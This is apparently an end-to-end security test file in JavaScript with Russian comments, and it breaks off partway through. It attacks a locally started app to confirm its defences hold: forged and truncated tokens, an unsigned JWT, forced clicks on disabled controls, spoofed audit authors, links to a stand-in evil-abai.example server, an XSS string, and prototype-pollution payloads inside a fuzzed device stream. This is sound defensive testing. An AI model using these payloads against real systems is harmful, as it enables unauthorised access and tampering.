/* ARCTIC BUSBAR AI v2.5.0-prod: tests/e2e-stage6-crash.js
   КРАШ-ТЕСТЫ ЭТАПА 6 В НАСТОЯЩЕМ БРАУЗЕРЕ: Б21 (взлом: попасть внутрь, обойти доступ, подделать данные, устроить разгром) и Б22 (потоки оборудования:
   непредсказуемые скачки, обрывы, мусор — интерфейс обязан остаться целым). Серверную часть тех же атак (сырой HTTP) проверяет server/tests/test_crash_security.py,
   пределы самого потока — tests/unit-core.js, фаза chaos; здесь — то, что видно только в браузере: консоль, DOM, хранилища, ссылки, фреймы, Worker плагинов.
   Тест САМ поднимает server/abai_server.py на свободном порту (чистая база, DEMO) и открывает настоящие Chromium-«устройства» (у каждого свой контекст).
   Блоки (ABAI_ONLY=1,2 — только указанные; код выхода 0 = всё зелёное):
     1  Роли и токены: консольные атаки оператора и жюри (сессия и конфиг заморожены), «нажать запрещённое» с подменёнными проверками, прямые запросы мимо интерфейса,
        поддельные / обрезанные токены, подмена автора журнала, чужой аккаунт, чужие сессии
     2  Ссылка и адрес в хэше: чужой сервер (вопрос и отказ; список SERVER_ALLOW), опасные адреса, прототипное загрязнение, повтор одноразового QR
     3  Внедрение кода (XSS): полезная нагрузка в журнале, имени устройства, датчиках — ничего не исполняется ни в одном виде и окне
     4  Хранилище браузера: мусор во всех ключах abai.*, повтор токена после выхода, подмена sub
     5  Кликджекинг: чужой <iframe> (заголовки сервера и защита самой страницы, для хостинга без заголовков)
     6  Песочница плагинов: бесконечный цикл, выход наружу, распухание ответа, отравленный результат
     7  Шторм потока оборудования в живом интерфейсе: мусор, скачки, молчание, мигание источника — интерфейс цел, журнал не залит, телефон жюри цел
     8  Перебор пароля через интерфейс: блокировка с отсчётом (последним: блокирует аккаунт оператора на 30 с)
     99 Консоль: 0 ошибок (кроме ожидаемых отказов API 4xx: ответов сервера на нарочно враждебные запросы)
   Запуск (из корня проекта; нужен python3, статический сервер не нужен):  NODE_PATH=$(npm root -g) node tests/e2e-stage6-crash.js */
const { chromium } = require('playwright');
const fs = require('fs'), os = require('os'), net = require('net'), path = require('path'), cp = require('child_process'), http = require('http');
const ROOT = path.join(__dirname, '..'), OUT = path.join(__dirname, 'out');
fs.mkdirSync(OUT, { recursive: true });
let pass = 0, fail = 0; const fails = [];
const ok = (cond, name, extra) => { if (cond) { pass++; console.log('  ✓ ' + name); } else { fail++; fails.push(name + (extra ? ' :: ' + extra : '')); console.log('  ✗ ' + name + (extra ? '  →  ' + extra : '')); } };
const sleep = ms => new Promise(r => setTimeout(r, ms));
const ONLY = (process.env.ABAI_ONLY || '').split(',').filter(Boolean), want = n => !ONLY.length || ONLY.indexOf(String(n)) >= 0;
const shot = (page, name) => page.screenshot({ path: path.join(OUT, name) }).catch(() => {});
const PHONE = { viewport: { width: 375, height: 812 }, deviceScaleFactor: 2, hasTouch: true, isMobile: true };
const EXPECTED = /status of 4\d\d|HTTP 4\d\d: \S*\/api\/v1\/|ERR_BLOCKED_BY_RESPONSE|chrome-error|Refused to frame/;           // отказы API (401/403/404/422/429 — ответы на нарочно враждебные запросы) и закрытые для вложения кадры ожидаемы; 4xx на файлах приложения — нет
const ADMIN = ['eng.rza', 'admin123'], OPER = ['disp.smena', 'operator123'], JURY = ['jury.qr', 'jury123'];
const BAD_TEXT = /\bNaN\b|\bundefined\b|\bInfinity\b|\[object Object\]/;

/* ---------------------------------------------------------------- сервер */
const freePort = () => new Promise((res, rej) => { const s = net.createServer(); s.once('error', rej); s.listen(0, '127.0.0.1', () => { const p = s.address().port; s.close(() => res(p)); }); });
async function startServer() {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'abai-crash-')), port = await freePort();
  const cfg = JSON.parse(fs.readFileSync(path.join(ROOT, 'server', 'config.json'), 'utf8'));
  cfg.demo = true; cfg.backup = Object.assign({}, cfg.backup, { enabled: false });
  fs.writeFileSync(path.join(dir, 'config.json'), JSON.stringify(cfg));
  const log = [], proc = cp.spawn(process.env.ABAI_PY || 'python3', [path.join(ROOT, 'server', 'abai_server.py'), '--config', path.join(dir, 'config.json'), '--host', '127.0.0.1', '--port', String(port), '--data', path.join(dir, 'data'), '--static', ROOT, '--demo', '--quiet'], { cwd: ROOT });
  proc.stdout.on('data', d => log.push(String(d))); proc.stderr.on('data', d => log.push(String(d)));
  const url = 'http://127.0.0.1:' + port;
  for (let i = 0; ; i++) {
    if (proc.exitCode !== null) throw new Error('сервер не запустился: ' + log.join('').slice(-400));
    if (i > 80) { proc.kill('SIGKILL'); throw new Error('сервер не ответил за 20 с: ' + log.join('').slice(-400)); }
    try { const r = await fetch(url + '/api/v1/health'); if (r.ok) break; } catch (e) { /* ещё запускается */ }
    await sleep(250);
  }
  return { url, port, dir, log, stop() { try { proc.kill('SIGTERM'); } catch (e) { /* уже закрыт */ } setTimeout(() => { try { fs.rmSync(dir, { recursive: true, force: true }); } catch (e) { /* ok */ } }, 600); } };
}
/* «хостинг без заголовков» (как GitHub Pages): отдаёт файлы проекта и НИЧЕГО не запрещает — проверка защиты самой страницы от вложения */
function startPlainHost() {
  const TYPES = { '.html': 'text/html; charset=utf-8', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.svg': 'image/svg+xml', '.png': 'image/png' };
  return new Promise(res => {
    const s = http.createServer((rq, rs) => {
      const u = decodeURIComponent(rq.url.split('?')[0]), f = path.join(ROOT, u === '/' ? 'index.html' : u);
      if (f.indexOf(ROOT) !== 0 || !fs.existsSync(f) || fs.statSync(f).isDirectory()) { rs.writeHead(404); rs.end('no'); return; }
      rs.writeHead(200, { 'Content-Type': TYPES[path.extname(f)] || 'application/octet-stream' }); fs.createReadStream(f).pipe(rs);
    });
    s.listen(0, '127.0.0.1', () => res({ url: 'http://127.0.0.1:' + s.address().port, stop: () => s.close() }));
  });
}
/* страница-«ловушка» на другом адресе: вкладывает чужой сайт в прозрачный <iframe> */
function startTrap(target) {
  return new Promise(res => {
    const s = http.createServer((rq, rs) => { rs.writeHead(200, { 'Content-Type': 'text/html; charset=utf-8' }); rs.end('<!doctype html><title>trap</title><iframe id="f" src="' + target + '" style="width:900px;height:600px;border:0"></iframe>'); });
    s.listen(0, '127.0.0.1', () => res({ url: 'http://127.0.0.1:' + s.address().port + '/', stop: () => s.close() }));
  });
}

/* ---------------------------------------------------------------- устройства */
function track(page, logs) {
  page.on('console', m => { if (['error', 'warning'].includes(m.type())) logs.push(m.type() + ': ' + m.text()); });
  page.on('pageerror', e => logs.push('PAGEERROR: ' + e.message));
  page.on('requestfailed', r => { if (!/\/events|\/relay/.test(r.url())) logs.push('REQFAILED: ' + r.url()); });
  page.on('response', r => { if (r.status() >= 400) logs.push('HTTP ' + r.status() + ': ' + r.url()); });
}
async function device(browser, opts) {
  const ctx = await browser.newContext(Object.assign({ viewport: { width: 1440, height: 900 }, deviceScaleFactor: 1 }, opts || {}));
  const page = await ctx.newPage(), logs = []; track(page, logs); return { ctx, page, logs, mobile: !!(opts && opts.isMobile) };
}
async function login(D, srv, [u, p]) {
  const page = D.page; await page.goto(srv.url + '/index.html'); await page.waitForSelector('#loginUser'); await sleep(900);
  await page.fill('#loginUser', u); await page.fill('#loginPass', p); await (D.mobile ? page.tap('#loginBtn') : page.click('#loginBtn'));
  await page.waitForFunction(() => !document.body.classList.contains('locked') && !!Store.session.user, null, { timeout: 12000 }); await sleep(1200);
}
async function waitFor(page, fn, arg, ms) { try { await page.waitForFunction(fn, arg, { timeout: ms || 10000, polling: 100 }); return true; } catch (e) { return false; } }
async function section(n, title, fn) {
  if (!want(n)) return; console.log('\n[' + n + '] ' + title);
  try { await fn(); } catch (e) { fail++; const em = String(e && e.message || e).split('\n').slice(0, 14).join(' ').replace(/\u001b\[[0-9;]*m/g, ''); fails.push('блок ' + n + ' аварийно завершён :: ' + em); console.log('  ✗ блок ' + n + ' аварийно завершён: ' + em); }
}
/* запрос к серверу ИЗ страницы, мимо интерфейса: tok = 'SESSION' (токен вкладки) | '' (без токена) | любая строка (как есть) */
const api = (page, method, p, body, tok) => page.evaluate(async ([m, u, b, t]) => {
  const h = { 'Content-Type': 'application/json' }, token = t === 'SESSION' ? sessionStorage.getItem('abai.s.tok') : t;
  if (token) h.Authorization = 'Bearer ' + token;
  try {
    const r = await fetch(location.origin + '/api/v1' + u, { method: m, headers: h, body: b === undefined || b === null ? undefined : JSON.stringify(b) });
    let j = null; try { j = await r.json(); } catch (e) { /* тело не JSON */ }
    return { status: r.status, json: j };
  } catch (e) { return { status: 0, error: String(e) }; }
}, [method, p, body === undefined ? null : body, tok === undefined ? 'SESSION' : tok]);
const tokenOf = page => page.evaluate(() => sessionStorage.getItem('abai.s.tok'));
const textOf = page => page.evaluate(() => document.body.innerText);
/* весь видимый текст и атрибуты не содержат NaN / undefined / Infinity / [object Object] */
const dirty = page => page.evaluate(re => {
  const R = new RegExp(re), out = [];
  document.querySelectorAll('#app section.view, #app .modal, #app .win, .wnd-wrap, #toasts, #auth').forEach(e => { const t = (e.innerText || '').replace(/__proto__,\s*NaN/g, ''); const m = t.match(R); if (m) out.push((e.id || e.className) + ': …' + t.slice(Math.max(0, m.index - 20), m.index + 24).replace(/\s+/g, ' ') + '…'); });
  document.querySelectorAll('#app *').forEach(e => { for (const a of e.attributes) if (/^(points|d|x|y|cx|cy|r|width|height|transform|viewBox|x1|x2|y1|y2|stroke-dasharray|opacity)$/.test(a.name) && R.test(a.value)) { out.push('<' + e.tagName.toLowerCase() + ' ' + a.name + '="' + a.value.slice(0, 40) + '">'); break; } });
  return out.slice(0, 6);
}, BAD_TEXT.source);

/* ---------------------------------------------------------------- «безумный» поток оборудования (функция исполняется ВНУТРИ страницы)
   Всё, что может прийти из канала связи: числа не в своём диапазоне, NaN и бесконечности, строки вместо чисел, вложенные объекты, огромные строки, __proto__ в ключах,
   недоделанные пакеты, лишние и неизвестные типы событий. Генератор «псевдослучайный» с зерном: упавший прогон можно повторить один в один. */
function chaosDriver() {
  const ch = window.__ch = { seed: 20261201, errs: 0, sent: 0 };
  window.addEventListener('error', () => { ch.errs++; });
  window.addEventListener('unhandledrejection', () => { ch.errs++; });
  ch.rnd = () => { ch.seed = (Math.imul(ch.seed, 1664525) + 1013904223) >>> 0; return ch.seed / 4294967296; };
  ch.pick = a => a[Math.floor(ch.rnd() * a.length)];
  ch.send = d => { ch.sent++; window.dispatchEvent(new CustomEvent('abai:hw', { detail: d })); };
  ch.sample = s => ch.send({ type: 'sample', sample: s });
  ch.sleep = ms => new Promise(r => setTimeout(r, ms));
  ch.tick = () => new Promise(r => { const m = new MessageChannel(); m.port1.onmessage = () => r(); m.port2.postMessage(0); });
  ch.good = o => Object.assign({ T: 35 + ch.rnd() * 0.6, Ta: -20, I: 700 + ch.rnd() * 5, U: 220, acc: 0.2, v: 3 }, o || {});
  ch.paced = async (ms, hz, make) => { const t0 = performance.now(); let n = 0; while (performance.now() - t0 < ms) { make(n++); await ch.sleep(1000 / hz); } return n; };
  const proto = JSON.parse('{"__proto__":{"polluted":1},"constructor":{"prototype":{"polluted":2}},"T":30,"I":700}');
  const BAD = [NaN, Infinity, -Infinity, '12', '12abc', 'NaN', '', ' ', null, undefined, true, false, {}, [], [1, 2], -0, 1e308, -1e308, 9007199254740993, 1e21, -1e21, 5e-324, 'x'.repeat(100000), { a: { b: [1, 2, { c: null }] } }, proto];
  ch.bad = () => ch.pick(BAD);
  ch.junkSample = () => { const s = {}; ['T', 'Ta', 'I', 'U', 'acc', 'vdc', 'soc', 'v', 'ts', 'in1', 'dgu', 'ats'].forEach(k => { if (ch.rnd() < 0.7) s[k] = ch.rnd() < 0.5 ? ch.bad() : ch.pick([-1, 0, 1, 2, 22, 100, 1e6]); }); return s; };
  const LONG = 'x'.repeat(1000000), ODD = [undefined, null, 5, {}, [], 'SAMPLE', 'constructor', '__proto__', 'toString', '', 'sample ', 'x'.repeat(100000)];
  ch.junk = () => {
    const r = ch.rnd();
    if (r < 0.08) return ch.pick([null, undefined, 0, 1, 'x', true, [], NaN, 'sample']);
    if (r < 0.16) return { type: ch.pick(ODD) };
    if (r < 0.28) return { type: 'sample', sample: ch.pick([null, undefined, 5, 'abc', [], [1, 2], {}, proto]) };
    if (r < 0.55) return { type: 'sample', sample: ch.junkSample() };
    if (r < 0.63) return { type: 'state', state: ch.pick(['connected', 'online', 'scanning', 'connecting', 'offline', 'closing', 5, {}, null, 'x'.repeat(100000)]), info: ch.pick([undefined, null, 5, 'str', {}, [], { kind: 'ws', url: 'x'.repeat(100000) }, { kind: 'serial', label: {}, baud: NaN }, { kind: 'serial', label: 'x'.repeat(5000), baud: 'fast' }]) };
    if (r < 0.73) return { type: 'log', dir: ch.pick(['tx', 'rx', 5, {}, null, undefined]), line: ch.pick([LONG, {}, [], NaN, '<img src=x onerror=alert(1)>', '\u0000‮​', 'ok line', 5, null, undefined]) };
    if (r < 0.81) return { type: 'i2c', devices: ch.pick([null, 5, 'x', {}, [], [null, 5, 'x', { addr: {}, n: 'a' }, { addr: '0x5A', n: 90, name: '<b>x</b>' }, { n: NaN }]]) };
    if (r < 0.93) return { type: 'devices', cancelled: ch.pick([true, false, 5, {}, null]), devices: ch.pick([null, 5, 'x', {}, [], [null, 5, { label: 5 }, { label: 'a'.repeat(100000), vid: 'x', pid: {} }, { label: 'COM1', vid: 4292, pid: 60000, granted: true, id: {} }], Array(1000).fill({ label: 'x' })]) };
    if (r < 0.97) return { type: 'error', code: ch.pick(['TIMEOUT', 5, {}, null, 'x'.repeat(100000), '__proto__']) };
    return { type: ch.pick(['fresh', 'unknown', 'ping', 'rate']) };
  };
  ch.snap = () => {
    const S = PINN.state(), bad = [], lens = {};
    const walk = (o, p, d) => { if (d > 3 || !o || typeof o !== 'object') return; Object.keys(o).forEach(k => { const v = o[k]; if (typeof v === 'number' && !isFinite(v)) bad.push(p + k); else if (v && typeof v === 'object') walk(v, p + k + '.', d + 1); }); };
    walk(S, '', 0);
    ['temp', 'cur', 'acc', 'vdc', 'rk', 'volt'].forEach(k => { const s = PINN.series(k); lens[k] = s.t.length; for (let i = 0; i < s.v.length; i++) if (!isFinite(s.v[i]) || !isFinite(s.t[i])) { bad.push('series.' + k + '[' + i + ']'); break; } });
    const al = S.alarm || {}, list = Store.audit.list(), cnt = k => list.filter(e => e.k === k).length, keys = {}; list.forEach(e => { keys[e.k] = (keys[e.k] || 0) + 1; });
    return {
      bad: bad.slice(0, 6), keys, ekf: !!(S.ekf && S.ekf.active), source: S.source, T: S.T, I: S.I, U: S.U, alarm: al.active ? al.kind : '', acked: !!al.acked, have: Object.assign({}, S.have), lens, errs: ch.errs, sent: ch.sent,
      polluted: ({}).polluted !== undefined || [].polluted !== undefined, audit: Store.audit.total(), pending: list.filter(e => e.pending).length,
      toasts: document.querySelectorAll('#toasts .toast').length, n: { blackout: cnt('ev.blackout'), on: cnt('ev.hw.on'), off: cnt('ev.hw.off'), storm: cnt('ev.storm'), ats: cnt('ev.ats.auto'), manual: cnt('ev.ats.manual') }
    };
  };
  ch.run = {
    clean: ms => ch.paced(ms, 20, () => ch.sample(ch.good())),
    garbage: async n => { for (let i = 0; i < n; i++) { if (i % 20 === 19) ch.sample(ch.good()); else ch.send(ch.junk()); if (i % 100 === 99) await ch.tick(); } return n; },
    flapU: ms => ch.paced(ms, 20, n => ch.sample(ch.good({ U: n % 2 ? 220 : 0 }))),
    jumps: ms => ch.paced(ms, 40, () => ch.sample({ T: ch.pick([-90, 1500, 20, 35, 600, -40]), Ta: ch.pick([-90, 150, -20]), I: ch.pick([0, 1e5, 700, 5]), U: ch.pick([0, 1200, 220, 110]), acc: ch.pick([0, 160, 0.2, 50]), v: ch.pick([0, 80, 3]), vdc: ch.pick([0, 1000, 24]), soc: ch.pick([0, 100, 50]) })),
    storm: async n => {
      const t0 = performance.now(), h0 = performance.memory ? performance.memory.usedJSHeapSize : 0; let T = 35;
      for (let i = 0; i < n; i++) {
        const r = ch.rnd();
        if (r < 0.6) { T = Math.min(120, Math.max(-60, T + (ch.rnd() - 0.5) * 6)); ch.sample({ T, Ta: -20, I: 400 + ch.rnd() * 600, U: 215 + ch.rnd() * 10, acc: ch.rnd(), v: ch.rnd() * 20 }); }
        else if (r < 0.9) ch.send(ch.junk()); else ch.sample(ch.junkSample());
        if (i % 100 === 99) await ch.tick();
      }
      return { n, ms: Math.round(performance.now() - t0), heap: performance.memory ? performance.memory.usedJSHeapSize - h0 : 0 };
    },
    flap: async cycles => { for (let i = 0; i < cycles; i++) { ch.send(i % 2 ? { type: 'stale' } : { type: 'state', state: 'idle' }); await ch.sleep(20); ch.sample(ch.good()); await ch.sleep(20); ch.sample(ch.good()); await ch.sleep(20); } return cycles; },
    drop: ms => ch.paced(ms, 5, () => ch.sample({ T: 35, Ta: -20, U: 220 }))
  };
}

(async () => {
  const browser = await chromium.launch(), allLogs = []; let srv = null; const X = {}, extra = [];
  try {
    srv = await startServer(); console.log('сервер синхронизации: ' + srv.url + '  (данные: ' + srv.dir + ')');
    const adm = await device(browser), opr = await device(browser), jur = await device(browser, PHONE);
    [adm, opr, jur].forEach(d => allLogs.push(d.logs)); Object.assign(X, { adm, opr, jur });
    await login(adm, srv, ADMIN); await login(opr, srv, OPER); await login(jur, srv, JURY);
    const ids = { adm: await adm.page.evaluate(() => Store.session.user.id), opr: await opr.page.evaluate(() => Store.session.user.id), jur: await jur.page.evaluate(() => Store.session.user.id) };
    /* слепок общего состояния сервера (без постоянно меняющейся подстанции): до и после атак он обязан совпасть */
    const snap = async () => {
      const s = await api(adm.page, 'GET', '/state'), u = await api(adm.page, 'GET', '/users'), d = Object.assign({}, s.json.docs); delete d.plant;
      return JSON.stringify({ docs: d, acct: s.json.acct, users: u.json && u.json.users });
    };
    const newCtx = async (opts, initScript) => {                                                      // «вкладка» без входа + запись всего, что она делает
      const ctx = await browser.newContext(Object.assign({ viewport: { width: 1200, height: 800 } }, opts || {})), page = await ctx.newPage(), rec = { dialogs: [], hits: [], reqs: [], logs: [] };
      track(page, rec.logs); extra.push(rec.logs);
      page.on('dialog', d => { rec.dialogs.push(d.message()); (rec.accept ? d.accept() : d.dismiss()).catch(() => {}); });
      page.on('request', r => rec.reqs.push(r.url()));
      await page.route(/(evil|trusted)-abai\.example/, route => { rec.hits.push(route.request().url()); route.fulfill({ status: 200, contentType: 'application/json', headers: { 'access-control-allow-origin': '*' }, body: JSON.stringify({ ok: true, name: 'ARCTIC BUSBAR AI', demo: true }) }); });
      if (initScript) await ctx.addInitScript(initScript);
      return { ctx, page, rec };
    };

    /* ---------------------------------------------------------------- 1 */
    await section(1, 'Роли и токены: консоль, «нажать запрещённое», прямые запросы, поддельные токены, автор журнала, чужие аккаунты и сессии', async () => {
      /* 1.1 сессия и конфиг в консоли неизменяемы */
      for (const [n, D, role] of [['оператор', opr, 'operator'], ['жюри', jur, 'jury']]) {
        const r = await D.page.evaluate(() => {
          const u = Store.session.user, tries = {}, c0 = JSON.stringify({ d: ABAI_CONFIG.DEMO_MODE, a: ABAI_CONFIG.SERVER_ALLOW, v: ABAI_CONFIG.VERSION, b: ABAI_CONFIG.API_BASE }), p0 = JSON.stringify(u.perms || null), role0 = u.role, id0 = u.id;
          const t = (k, f) => { try { f(); tries[k] = 'тихо'; } catch (e) { tries[k] = 'исключение'; } };
          t('role', () => { u.role = 'admin'; }); t('id', () => { u.id = 1; }); t('perms', () => { Object.keys(u.perms || {}).forEach(k => { u.perms[k] = true; }); });
          t('session', () => { Store.session = { user: { role: 'admin', id: 1, perms: {} } }; }); t('user', () => { Store.session.user = { role: 'admin' }; });
          t('cfg', () => { ABAI_CONFIG.DEMO_MODE = !ABAI_CONFIG.DEMO_MODE; ABAI_CONFIG.SERVER_ALLOW = ['*']; delete ABAI_CONFIG.VERSION; ABAI_CONFIG.API_BASE = 'https://evil.example'; });
          return { role0, id0, role: Store.session.user.role, id: Store.session.user.id, p0, p: JSON.stringify(Store.session.user.perms || null), c0, c: JSON.stringify({ d: ABAI_CONFIG.DEMO_MODE, a: ABAI_CONFIG.SERVER_ALLOW, v: ABAI_CONFIG.VERSION, b: ABAI_CONFIG.API_BASE }) };
        });
        ok(r.role === role && r.role0 === role && r.id === r.id0 && r.p === r.p0, n + ': консоль не может ни повысить роль, ни сменить id, ни выдать себе права (Store.session.user заморожен)', JSON.stringify(r));
        ok(r.c === r.c0, n + ': конфигурацию (DEMO_MODE, SERVER_ALLOW, VERSION, API_BASE) из консоли не изменить', r.c0 + ' → ' + r.c);
      }
      /* 1.2 интерфейс с подменёнными проверками: всё выключенное «включаем» и нажимаем — сервер всё равно откажет, общее состояние не меняется */
      const before = await snap();
      const pl0 = await opr.page.evaluate(() => Store.plugins.list().map(p => p.id + ':' + p.on).join());
      await opr.page.evaluate(() => { try { Store.can = () => true; } catch (e) { /* заморожен */ } });
      const clicked = await opr.page.evaluate(async () => {
        let n = 0;
        for (const el of document.querySelectorAll('#app [disabled], #app [aria-disabled="true"], #app [data-perm], #app input[data-pl-on], #app [data-rbac], #app [data-pl-edit], #app [data-pl-del]')) {
          el.disabled = false; el.removeAttribute('disabled'); el.removeAttribute('aria-disabled'); el.hidden = false;
          try { el.click(); n++; } catch (e) { /* не нажимается */ }
        }
        return n;
      });
      await sleep(2500);
      ok(clicked >= 1, 'оператор: в интерфейсе нашлось и «нажато» с принудительно снятым disabled: ' + clicked + ' элементов');
      ok(await snap() === before, 'после этого общее состояние сервера (пороги, плагины, датчики, калибровка, полярная ночь, права, настройки) не изменилось ни на байт');
      ok(await opr.page.evaluate(() => Store.plugins.list().map(p => p.id + ':' + p.on).join()) === pl0, 'и на самом устройстве оператора переключатели плагинов вернулись к серверному состоянию (клиент не врёт сам себе)');
      /* 1.3 прямые запросы с токеном оператора */
      const A = ids.adm, O = ids.opr;
      const DENY = [['GET', '/users'], ['PUT', '/rbac/' + A + '/CAN_MANAGE_PLUGINS', { value: true }], ['PUT', '/rbac/' + O + '/CAN_EDIT_PINN', { value: true }], ['POST', '/admin/reset-demo', {}], ['POST', '/admin/backup', {}], ['GET', '/admin/backups'],
        ['GET', '/pwd/requests'], ['POST', '/pwd/PW-AAAA1111/resolve', { approve: true }], ['GET', '/pwd/PW-AAAA1111/temp'],
        ['PUT', '/docs/thr', { patch: {} }], ['PUT', '/docs/plugins', { patch: {} }], ['PUT', '/docs/sensors', { patch: {} }], ['PUT', '/docs/pinncal', { val: {} }], ['PUT', '/docs/polar', { val: {} }], ['PUT', '/docs/plant', { val: {} }],
        ['POST', '/audit/TX-1/rollback', {}], ['POST', '/audit', { cat: 'RBAC', k: 'ev.rbac.x' }], ['POST', '/audit', { cat: 'THRESHOLD', k: 'ev.thr.x' }], ['POST', '/audit', { cat: 'AUTH', k: 'ev.login' }], ['POST', '/audit', { cat: 'SECURITY', k: 'ev.sec.login.fail' }],
        ['POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.polar' }], ['POST', '/audit', { cat: 'PLUGIN', k: 'ev.plugin.on' }], ['POST', '/relay', { topic: 'plant', msg: { k: 'tick', s: {} } }], ['POST', '/relay', { topic: 'plant', msg: { k: 'cmd', c: 'act', a: ['transfer'] } }]];
      const bad = []; for (const [m, p, b] of DENY) { const r = await api(opr.page, m, p, b); if (r.status !== 403) bad.push(m + ' ' + p + ' → ' + r.status); }
      ok(bad.length === 0, 'оператор напрямую (мимо интерфейса) получает 403 на все ' + DENY.length + ' запрещённых запросов: админка, права, резерв, заявки, документы, откат, чужие категории журнала, relay подстанции', bad.join(' | '));
      const bad2 = []; for (const [m, p, b] of DENY.filter(x => x[0] !== 'GET' || /\/users$|pwd|admin/.test(x[1]))) { const r = await api(jur.page, m, p, b); if (r.status !== 403) bad2.push(m + ' ' + p + ' → ' + r.status); }
      ok(bad2.length === 0, 'наблюдатель жюри — то же самое: 403 на все запрещённые запросы', bad2.join(' | '));
      ok(await snap() === before, 'после ' + (DENY.length * 2) + ' запрещённых запросов состояние сервера по-прежнему не изменилось');
      /* 1.4 поддельные токены */
      const real = await tokenOf(opr.page), flip = t => t.slice(0, -1) + (t.slice(-1) === 'A' ? 'B' : 'A'), mid = t => t.slice(0, 12) + (t[12] === 'a' ? 'b' : 'a') + t.slice(13);
      const TOK = { 'без токена': '', 'мусор': 'garbage', 'пустой abt1.': 'abt1.', 'обрезанный': real.slice(0, real.length - 6), 'с лишним хвостом': real + 'x', 'последний символ изменён': flip(real), 'символ внутри изменён': mid(real), 'чужой формат (JWT none)': 'eyJhbGciOiJub25lIn0.eyJzdWIiOjEwNzM4MTksInJvbGUiOiJhZG1pbiJ9.', 'огромный (20 КБ)': 'abt1.' + 'A'.repeat(20000), 'два токена через пробел': real + ' ' + real };
      const EP = [['GET', '/me'], ['GET', '/state'], ['GET', '/audit'], ['POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.theme' }], ['PUT', '/docs/thr', { patch: {} }], ['GET', '/users'], ['POST', '/relay', { topic: 'plant', msg: { k: 'hello' } }], ['GET', '/events?since=0&wait=0']];
      const bad3 = [];
      for (const [name, tk] of Object.entries(TOK)) for (const [m, p, b] of EP) { const r = await api(opr.page, m, p, b, tk); if (r.status !== 401 && r.status !== 400 && r.status !== 431) bad3.push(name + ' · ' + m + ' ' + p + ' → ' + r.status); }
      ok(bad3.length === 0, 'поддельный / обрезанный / чужой токен (' + Object.keys(TOK).length + ' видов × ' + EP.length + ' запросов) не пускает никуда: только 401 (400 / 431 для заведомо кривых), ни одного 200 и ни одного 500', bad3.slice(0, 4).join(' | '));
      ok((await api(opr.page, 'GET', '/me?token=' + encodeURIComponent(real), undefined, '')).status === 401 && (await api(opr.page, 'GET', '/state?access_token=' + encodeURIComponent(real), undefined, '')).status === 401, 'токен в строке запроса (?token= / ?access_token=) не принимается — только заголовок Authorization');
      /* 1.5 автор записи журнала берётся из сессии, подделать нельзя */
      const forged = await api(opr.page, 'POST', '/audit', { cat: 'CONFIG', k: 'ev.cfg.theme', node: 'forge', old: 'dark', nw: 'light', user: ADMIN[0], userId: A, role: 'admin', fio: 'Левицкий А.Р.', sys: true, usr: 'admin' });
      const fe = forged.json && forged.json.entry;
      ok(forged.status === 200 && fe && fe.userId === O && fe.role === 'operator' && fe.user !== 'Левицкий А.Р.', 'оператор шлёт запись журнала «от имени администратора» (user / userId / role / fio / sys): сервер ставит автора ИЗ СЕССИИ — оператор', JSON.stringify(fe && { u: fe.user, id: fe.userId, r: fe.role }));
      ok(await waitFor(adm.page, id => { const e = Store.audit.list().find(x => x.id === id); return !!e && e.role === 'operator'; }, fe && fe.id, 6000), 'и на экране администратора эта запись показана как запись оператора');
      /* 1.6 чужой аккаунт и чужие сессии */
      const s0 = JSON.parse(await snap()).acct;
      await api(opr.page, 'PUT', '/acct/settings?uid=' + A + '&userId=' + A, { patch: { theme: 'light', accent: 'amber', uid: A, userId: A } });
      ok(JSON.stringify(JSON.parse(await snap()).acct) === JSON.stringify(s0), 'оператор пишет настройки с uid / userId администратора в строке и в теле: настройки администратора не тронуты (аккаунт берётся только из сессии)');
      const admSid = await adm.page.evaluate(() => (Store.session.info && Store.session.info.sid) || null) || (await api(adm.page, 'GET', '/me')).json.session.sid;
      const ls = await api(opr.page, 'GET', '/sessions'), lst = (ls.json && (ls.json.sessions || ls.json.items)) || [];
      ok(ls.status === 200 && lst.length >= 1 && !lst.some(s => s.sid === admSid), 'список сессий оператора содержит только его собственные (сессии администратора среди них нет)');
      const d1 = await api(opr.page, 'DELETE', '/sessions/' + admSid), d2 = await api(opr.page, 'PATCH', '/sessions/' + admSid, { name: 'pwned' });
      ok([403, 404].includes(d1.status) && [403, 404].includes(d2.status), 'оператор не может ни завершить, ни переименовать чужую сессию (' + d1.status + ' / ' + d2.status + ')');
      ok((await api(adm.page, 'GET', '/me')).status === 200, 'сессия администратора после всего этого жива');
    });

    /* ---------------------------------------------------------------- 2 */
    await section(2, 'Ссылка и адрес в хэше: чужой сервер, опасные адреса, загрязнение прототипа, повтор одноразового QR', async () => {
      const EVIL = 'https://evil-abai.example', TRUST = 'https://trusted-abai.example', TOKEN = 'qr1.' + 'A'.repeat(22), enc = encodeURIComponent;
      const link = (srvUrl, tok) => srv.url + '/index.html#' + (srvUrl ? 'abai-srv=' + enc(srvUrl) + '&' : '') + 'abai-qr=' + enc(tok === undefined ? TOKEN : tok);
      const open = async (c, url) => { await c.page.goto(url); await c.page.waitForSelector('#loginUser', { state: 'attached' }); await sleep(1500); };
      const info = c => c.page.evaluate(() => ({ base: Net.base(), mode: Net.mode(), srv: sessionStorage.getItem('abai.s.srv'), ok: sessionStorage.getItem('abai.s.srvok'), msg: (document.getElementById('authMsg') || {}).hidden === false ? document.getElementById('authMsg').textContent : '' }));
      const REFUSED = /не подтверждён|was not confirmed|未获确认|расталмады|не пацверджаны|не підтверджено/;
      /* A: чужой публичный адрес вместе с токеном → вопрос с именем хоста; отказ → ничего не уходит на чужой адрес */
      let c = await newCtx(); await open(c, link(EVIL)); let i = await info(c);
      ok(c.rec.dialogs.length === 1 && /evil-abai\.example/.test(c.rec.dialogs[0]), 'ссылка с адресом ЧУЖОГО сервера: человеку задан вопрос с именем хоста', JSON.stringify(c.rec.dialogs));
      ok(c.rec.hits.length === 0 && i.base === srv.url && i.mode === 'remote' && i.srv !== EVIL && !c.rec.reqs.some(u => /evil-abai/.test(u)), 'отказ: на чужой адрес не ушло ни одного запроса, страница осталась на своём сервере', JSON.stringify(i));
      ok(REFUSED.test(i.msg), 'на экране входа сказано, что адрес не подтверждён и не используется', i.msg); await c.ctx.close();
      /* B: согласие → адрес принят и запомнен до конца вкладки, при F5 второй раз не спрашивают */
      c = await newCtx(); c.rec.accept = true; await open(c, link(EVIL)); i = await info(c);
